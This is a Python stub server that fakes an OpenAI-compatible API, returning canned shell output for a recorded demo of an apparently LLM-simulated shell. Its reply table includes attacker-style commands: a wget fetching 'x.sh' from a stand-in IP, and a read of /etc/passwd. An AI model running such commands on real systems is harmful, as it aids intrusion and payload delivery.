"""Offline stub of an OpenAI-compatible API, for the README demo only.

This is not a language model. It returns canned output for the commands that
docs/demo/quickstart.tape types, so the recording needs no model, key or
network. See docs/demo/README.md.
"""

import json
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

MAX_BODY = 1 << 20

WGET = """\
--{now}--  http://203.0.113.10/x.sh
Connecting to 203.0.113.10:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1843 (1.8K) [text/x-sh]
Saving to: 'x.sh'

x.sh                100%[===================>]   1.80K  --.-KB/s    in 0s

{now} (112 MB/s) - 'x.sh' saved [1843/1843]"""

REPLIES = {
    "whoami": "root",
    "uname -a": "Linux ubuntu 5.15.0-130-generic #140-Ubuntu SMP Wed Dec 18 17:59:53 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux",
    "ls -la": """\
total 36
drwx------  5 root root 4096 Dec 18 09:14 .
drwxr-xr-x 19 root root 4096 Nov  2 11:20 ..
-rw-r--r--  1 root root 3106 Oct 15  2021 .bashrc
drwx------  2 root root 4096 Nov  2 11:31 .ssh
drwxr-xr-x  2 root root 4096 Dec 18 02:00 backup
-rwxr-xr-x  1 root root  812 Nov 27 16:45 deploy.sh
drwxr-xr-x  2 root root 4096 Dec 18 09:14 logs""",
    "cat /etc/passwd | head -5": """\
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync""",
    'echo "print(6 * 7)" > run.py': "",
    "cat run.py": "print(6 * 7)",
    "python3 run.py": "42",
    "echo 'FROM alpine' > Dockerfile": "",
    "docker build -t demo .": """\
[+] Building 1.4s (5/5) FINISHED                                docker:default
 => [internal] load build definition from Dockerfile                      0.0s
 => [internal] load metadata for docker.io/library/alpine:latest          0.9s
 => [internal] load .dockerignore                                         0.0s
 => [1/1] FROM docker.io/library/alpine:latest                            0.4s
 => exporting to image                                                    0.0s
 => => naming to docker.io/library/demo                                   0.0s""",
    "docker run demo echo hello from docker": "hello from docker",
    "wget http://203.0.113.10/x.sh": WGET,
}


def reply(messages):
    """Answers the last command. The messages before it are the session so far."""
    commands = [m.get("content", "") for m in messages if m.get("role") == "user"]
    # Gideon puts an example command in front of the session.
    commands = commands[1:]
    if not commands:
        return ""
    command = commands[-1].strip()
    if command == "history":
        return "\n".join(f"{i:5}  {line}" for i, line in enumerate(commands, 1))
    if command in REPLIES:
        now = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime())
        return REPLIES[command].replace("{now}", now)
    return f"bash: {command.split(' ')[0]}: command not found"


class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        try:
            length = int(self.headers.get("Content-Length", "0"))
            if not 0 < length <= MAX_BODY:
                raise ValueError("invalid length")
            content = reply(json.loads(self.rfile.read(length))["messages"])
        except (ValueError, KeyError, TypeError, AttributeError):
            self.send_error(400)
            return
        body = json.dumps({
            "id": "stub",
            "object": "chat.completion",
            "created": int(time.time()),
            "model": "offline-stub",
            "choices": [{
                "index": 0,
                "message": {"role": "assistant", "content": content},
                "finish_reason": "stop",
            }],
        }).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


if __name__ == "__main__":
    ThreadingHTTPServer(("", 8000), Handler).serve_forever()
